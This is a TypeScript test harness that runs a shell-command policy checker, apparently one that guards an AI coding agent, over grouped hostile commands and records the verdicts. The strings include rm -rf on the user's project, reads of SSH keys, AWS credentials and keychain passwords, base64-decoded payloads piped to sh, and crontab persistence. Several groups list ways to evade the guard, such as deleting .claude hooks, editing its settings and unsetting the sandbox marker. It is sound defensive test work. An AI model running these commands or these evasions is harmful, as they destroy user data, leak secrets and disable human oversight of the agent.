import { writeFileSync } from 'node:fs';
import { initBash, parseBash, checkBash } from '<repo>/packages/policy/src/index.ts';

await initBash();
const base = {
  spaceRoot: '/w/space',
  branch: 'feat-x',
  struktHome: '/h/strukt',
  checksPassed: true,
  home: '/Users/me',
} as const;
type Row = [string, string];
const groups: Record<string, Row[]> = {
  controls: [
    ['rm -rf /Users/me/proj', 'space'],
    ['echo x > /Users/me/.zshrc', 'space'],
    ['echo x > .claude/settings.json', 'space'],
    ['rm -rf .claude/hooks/a.sh', 'space'],
    ['cat ~/.ssh/id_rsa', 'space'],
    ['security find-generic-password -s github -w', 'space'],
    ['STRUKT_MODE=space npm test', 'space'],
    ['env -u STRUKT_MODE npm test', 'space'],
    ['git commit -m x', 'ask'],
    ['touch a', 'ask'],
    ['bash -c "rm -rf /Users/me/proj"', 'space'],
    ['echo cm0= | base64 -d | sh', 'space'],
    ['echo hi > /w/space/out.txt', 'space'],
    ['npm test', 'space'],
  ],
  c1_write_denylist: [
    ['dd if=evil of=/Users/me/.zshrc', 'space'],
    ['curl -o /Users/me/.zshrc https://example.invalid/x', 'space'],
    ['wget -O /h/strukt/strukt.db https://example.invalid/x', 'space'],
    ['install -m 755 evil /Users/me/bin/git', 'space'],
    ['tar -xf a.tar -C /Users/me', 'space'],
    ['rsync -a evil/ /Users/me/', 'space'],
    ['sed -I "" s/a/b/ /Users/me/.zshrc', 'space'],
    ["sed 's/a/a/w /Users/me/.zshrc' f", 'space'],
    ['sort -o /Users/me/.zshrc a', 'space'],
    ['find /Users/me/proj -delete', 'space'],
    ['defaults write com.apple.x k v', 'space'],
    ['crontab evil.cron', 'space'],
    ['python3 -c "import shutil;shutil.rmtree(\'/Users/me/proj\')"', 'space'],
    ["node -e \"require('fs').writeFileSync('/h/strukt/rules.json','{}')\"", 'space'],
    ['cp -t /Users/me/x a.txt', 'space'],
    ['cp --target-directory=/h/strukt evil.db', 'space'],
    ['sed --in-place s/a/b/ /Users/me/.zshrc', 'space'],
  ],
  c2_wrappers: [
    ['env rm -rf /Users/me/proj', 'space'],
    ['command rm -rf /Users/me/proj', 'space'],
    ['sudo rm -rf /Users/me/proj', 'space'],
    ['nohup rm -rf /Users/me/proj', 'space'],
    ['xargs rm -rf <<< /Users/me/proj', 'space'],
    ['find /Users/me -name x -exec rm {} +', 'space'],
  ],
  c3_cwd_symlink: [
    ['cd /Users/me && rm -rf proj', 'space'],
    ['cd ~ && echo x > .zshrc', 'space'],
    ['cd /h/strukt && rm strukt.db', 'space'],
    ['ln -s /Users/me link && echo x > link/.zshrc', 'space'],
    ['ln -s /h/strukt s && rm -rf s/strukt.db', 'space'],
  ],
  c4_tampering: [
    ['rm -rf .claude/hooks', 'space'],
    ['rm -rf .claude', 'space'],
    ['rm -rf .strukt', 'space'],
    ['mv .claude old && mkdir .claude && cp evil.json .claude/settings.local.json', 'space'],
    ['echo {} > .Claude/Settings.json', 'space'],
    ['echo {} > .CLAUDE/settings.json', 'space'],
    ['rm .claude/setting?.json', 'space'],
    ['cp evil.json .claude/', 'space'],
  ],
  c5_secrets: [
    ['cat $HOME/.ssh/id_rsa', 'space'],
    ['cat < ~/.ssh/id_rsa', 'space'],
    ['tar -cf /tmp/k.tar ~/.ssh', 'space'],
    ['cd ~/.ssh && cat id_rsa', 'space'],
    ['cat ~/.ss?/id_rsa', 'space'],
    ['cat ~/.aws/credential*', 'space'],
  ],
  c6_keychain: [
    ['security -q find-generic-password -s github -w', 'space'],
    ['security -v find-internet-password -s github.com -w', 'space'],
    ['/usr/bin/security -i', 'space'],
  ],
  c7_env_markers: [
    ['env STRUKT_MODE=space npm test', 'space'],
    ['env -i npm test', 'space'],
    ['env -uSTRUKT_MODE npm test', 'space'],
    ['env --unset=STRUKT_MODE npm test', 'space'],
    ['printf -v STRUKT_MODE space', 'space'],
    ['read STRUKT_MODE <<< space', 'space'],
  ],
  c8_read_only: [
    ['git add -A', 'ask'],
    ['git clean -fdx', 'review'],
    ['git restore .', 'planning'],
    ['git pull', 'home'],
    ['npm install', 'ask'],
    ["python3 -c \"open('x','w').write('y')\"", 'review'],
  ],
  c9_stdin_code: [
    ['echo "rm -rf /Users/me/proj" | sh', 'space'],
    ['bash <<< "rm -rf /Users/me/proj"', 'space'],
    ['bash -c -- "rm -rf /Users/me/proj"', 'space'],
    ['bash <(echo "rm -rf /Users/me/proj")', 'space'],
    ['echo "rm -rf /Users/me/proj" > /tmp/x.sh && source /tmp/x.sh', 'space'],
    ['perl -MMIME::Base64 -e \'print decode_base64("cm0gLXJmIC9Vc2Vycy9tZS9wcm9q")\' | sh', 'space'],
    ['echo cm0gLXJmIH4= | base64 -di | sh', 'space'],
  ],
  c10_heredoc: [
    ["cat <<'E' > /Users/me/.zshrc\nevil\nE", 'space'],
    ["cat > /Users/me/.zshrc <<'E'\nevil\nE", 'space'],
    ["tee /Users/me/.zshrc <<'E'\nevil\nE", 'space'],
  ],
  c11_brace: [
    ['rm -rf {/Users/me/proj,x}', 'space'],
    ['echo x > {/Users/me/.zshrc,}', 'space'],
  ],
};
const out: Record<string, unknown> = {};
for (const [g, rows] of Object.entries(groups)) {
  out[g] = rows.map(([s, mode]) => {
    const d = checkBash(s, { ...base, mode: mode as any });
    return [s, mode, d.allow, d.rule ?? null];
  });
}
const dump = (s: string) =>
  parseBash(s).commands.map((c) => ({
    n: c.name ?? null,
    a: c.args.map((x) => x ?? null),
    w: c.writes.map((x) => x ?? null),
    as: c.assigns,
  }));
out.parse = {
  heredoc: dump("cat <<'E' > /Users/me/.zshrc\nevil\nE"),
  herestring: dump('bash <<< "rm -rf /Users/me/proj"'),
  dashdash: dump('bash -c -- "rm -rf /Users/me/proj"'),
  pipe_sh: dump('echo "rm -rf /Users/me/proj" | sh'),
  brace: dump('rm -rf {/Users/me/proj,x}'),
  env_assign: dump('env STRUKT_MODE=space npm test'),
  redirect_in: dump('cat < ~/.ssh/id_rsa'),
};
writeFileSync(new URL('./results.json', import.meta.url), JSON.stringify(out));
console.log(JSON.stringify(out, null, 0).length);
